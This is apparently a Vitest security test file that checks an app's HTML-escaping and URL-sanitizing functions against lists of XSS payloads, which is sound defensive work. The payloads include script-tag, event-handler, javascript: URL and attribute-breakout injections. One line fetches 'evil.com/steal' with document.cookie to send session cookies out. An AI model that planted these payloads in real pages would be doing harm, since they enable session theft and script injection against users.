/**
 * Security tests for XSS prevention.
 * Tests that user input is properly sanitized to prevent XSS attacks.
 */

import { describe, it, expect } from "vitest";
import { escapeHtml, sanitizeContent, stripHtml, sanitizeUrl } from "../../src/lib/sanitize";

describe("XSS Security Tests", () => {
  describe("Script Injection", () => {
    const scriptPayloads = [
      '<script>alert("XSS")</script>',
      '<script>document.cookie</script>',
      '<script src="https://evil.com/xss.js"></script>',
      '<script>fetch("https://evil.com/steal?cookie="+document.cookie)</script>',
      '<SCRIPT>alert(1)</SCRIPT>',
      '<ScRiPt>alert(1)</ScRiPt>',
      '"><script>alert(1)</script>',
      "';alert(1);//",
    ];

    scriptPayloads.forEach((payload, index) => {
      it(`should sanitize script injection payload ${index + 1}`, () => {
        const sanitized = escapeHtml(payload);
        expect(sanitized).not.toContain("<script");
        expect(sanitized).not.toContain("</script>");
      });
    });
  });

  describe("Event Handler Injection", () => {
    const eventPayloads = [
      '<img src="x" onerror="alert(1)">',
      '<body onload="alert(1)">',
      '<div onmouseover="alert(1)">hover me</div>',
      '<input onfocus="alert(1)" autofocus>',
      '<svg onload="alert(1)">',
      '<marquee onstart="alert(1)">',
      '<video><source onerror="alert(1)">',
      '<details open ontoggle="alert(1)">',
    ];

    eventPayloads.forEach((payload, index) => {
      it(`should sanitize event handler payload ${index + 1}`, () => {
        const sanitized = sanitizeContent(payload);
        expect(sanitized).not.toMatch(/on\w+\s*=/i);
      });
    });
  });

  describe("URL Injection", () => {
    const urlPayloads = [
      'javascript:alert(1)',
      'JAVASCRIPT:alert(1)',
      'javascript&#58;alert(1)',
      'java\nscript:alert(1)',
      'java\tscript:alert(1)',
      '&#106;avascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:msgbox(1)',
    ];

    urlPayloads.forEach((payload, index) => {
      it(`should block dangerous URL payload ${index + 1}`, () => {
        const result = sanitizeUrl(payload);
        expect(result).toBe("");
      });
    });

    it("should allow safe URLs", () => {
      expect(sanitizeUrl("https://example.com")).toBe("https://example.com");
      expect(sanitizeUrl("http://example.com/path")).toBe("http://example.com/path");
      expect(sanitizeUrl("/relative/path")).toBe("/relative/path");
    });
  });

  describe("HTML Entity Encoding", () => {
    it("should encode less than sign", () => {
      expect(escapeHtml("<")).toBe("&lt;");
    });

    it("should encode greater than sign", () => {
      expect(escapeHtml(">")).toBe("&gt;");
    });

    it("should encode ampersand", () => {
      expect(escapeHtml("&")).toBe("&amp;");
    });

    it("should encode double quotes", () => {
      expect(escapeHtml('"')).toBe("&quot;");
    });

    it("should encode single quotes", () => {
      const result = escapeHtml("'");
      // Accept either decimal or hex encoding
      expect(result === "&#039;" || result === "&#x27;").toBe(true);
    });

    it("should encode all special characters in a string", () => {
      const input = '<script>alert("test")</script>';
      const sanitized = escapeHtml(input);
      expect(sanitized).not.toContain("<");
      expect(sanitized).not.toContain(">");
      expect(sanitized).not.toContain('"');
    });
  });

  describe("Attribute Injection", () => {
    const attrPayloads = [
      '" onclick="alert(1)"',
      "' onclick='alert(1)'",
      '"><img src=x onerror=alert(1)>',
      "' onfocus='alert(1)' autofocus='",
      '" style="background:url(javascript:alert(1))"',
    ];

    attrPayloads.forEach((payload, index) => {
      it(`should escape attribute injection payload ${index + 1}`, () => {
        const sanitized = escapeHtml(payload);
        // Quotes should be escaped, preventing attribute breakout
        expect(sanitized).not.toContain('"');
        expect(sanitized).not.toContain("'");
        // Angle brackets should be escaped
        expect(sanitized).not.toContain("<");
        expect(sanitized).not.toContain(">");
      });
    });
  });

  describe("Strip HTML", () => {
    it("should remove all HTML tags", () => {
      const input = '<p>Hello <strong>World</strong>!</p>';
      expect(stripHtml(input)).toBe("Hello World!");
    });

    it("should handle nested tags", () => {
      const input = '<div><p><span>Text</span></p></div>';
      expect(stripHtml(input)).toBe("Text");
    });

    it("should handle self-closing tags", () => {
      const input = 'Line 1<br/>Line 2<hr/>End';
      expect(stripHtml(input)).toBe("Line 1Line 2End");
    });

    it("should handle malformed HTML", () => {
      const input = '<p>Unclosed<div>Nested</p></div>';
      const result = stripHtml(input);
      expect(result).not.toContain("<");
      expect(result).not.toContain(">");
    });
  });

  describe("Content Type Specific Sanitization", () => {
    describe("Task Title", () => {
      it("should sanitize task titles", () => {
        const maliciousTitle = '<script>alert("XSS")</script>Task';
        const sanitized = escapeHtml(maliciousTitle);
        expect(sanitized).not.toContain("<script>");
      });
    });

    describe("Task Description", () => {
      it("should sanitize task descriptions", () => {
        const maliciousDesc = 'Normal text<img src=x onerror=alert(1)>more text';
        const sanitized = sanitizeContent(maliciousDesc);
        // HTML is escaped so img tag won't execute
        expect(sanitized).not.toContain("<img");
        expect(sanitized).toContain("&lt;img");
      });
    });

    describe("Comments/Messages", () => {
      it("should sanitize user comments", () => {
        const maliciousComment = 'Check out this link: <a href="javascript:alert(1)">click</a>';
        const sanitized = sanitizeContent(maliciousComment);
        // HTML is escaped, so the script won't execute
        expect(sanitized).not.toContain("<a");
        expect(sanitized).not.toContain("</a>");
      });
    });

    describe("User Names", () => {
      it("should sanitize display names", () => {
        const maliciousName = '<img src=x onerror=alert(1)>John';
        const sanitized = escapeHtml(maliciousName);
        expect(sanitized).not.toContain("<img");
      });
    });
  });

  describe("Bypass Prevention", () => {
    it("should handle encoded payloads", () => {
      const encoded = '&lt;script&gt;alert(1)&lt;/script&gt;';
      // Should encode ampersands to prevent double-encoding issues
      const sanitized = escapeHtml(encoded);
      expect(sanitized).toContain("&amp;");
      // The output should be safe - no executable script tags
      expect(sanitized).not.toContain("<script");
    });

    it("should handle unicode escapes", () => {
      const unicode = '\u003cscript\u003ealert(1)\u003c/script\u003e';
      const sanitized = escapeHtml(unicode);
      // Unicode escapes for < and > should be encoded
      expect(sanitized).not.toContain("<");
      expect(sanitized).not.toContain(">");
    });

    it("should handle null bytes by encoding angle brackets", () => {
      const nullByte = '<scr\0ipt>alert(1)</scr\0ipt>';
      const sanitized = escapeHtml(nullByte);
      // The angle brackets should be encoded regardless of null bytes
      expect(sanitized).not.toContain("<");
      expect(sanitized).not.toContain(">");
    });

    it("should handle mixed case", () => {
      const mixedCase = '<ScRiPt>alert(1)</sCrIpT>';
      const sanitized = escapeHtml(mixedCase);
      // Should not contain raw angle brackets
      expect(sanitized).not.toContain("<");
      expect(sanitized).not.toContain(">");
    });
  });

  describe("Safe Content Preservation", () => {
    it("should preserve normal text", () => {
      const normal = "Hello, World! This is a test message.";
      expect(escapeHtml(normal)).toBe(normal);
    });

    it("should preserve numbers", () => {
      const numbers = "12345 67.89 -100";
      expect(escapeHtml(numbers)).toBe(numbers);
    });

    it("should preserve safe punctuation", () => {
      const punctuation = "Hello! How are you? I'm fine.";
      const sanitized = escapeHtml(punctuation);
      expect(sanitized).toContain("!");
      expect(sanitized).toContain("?");
    });

    it("should preserve unicode characters", () => {
      const unicode = "Hello 你好 مرحبا 🎉";
      expect(escapeHtml(unicode)).toBe(unicode);
    });
  });
});
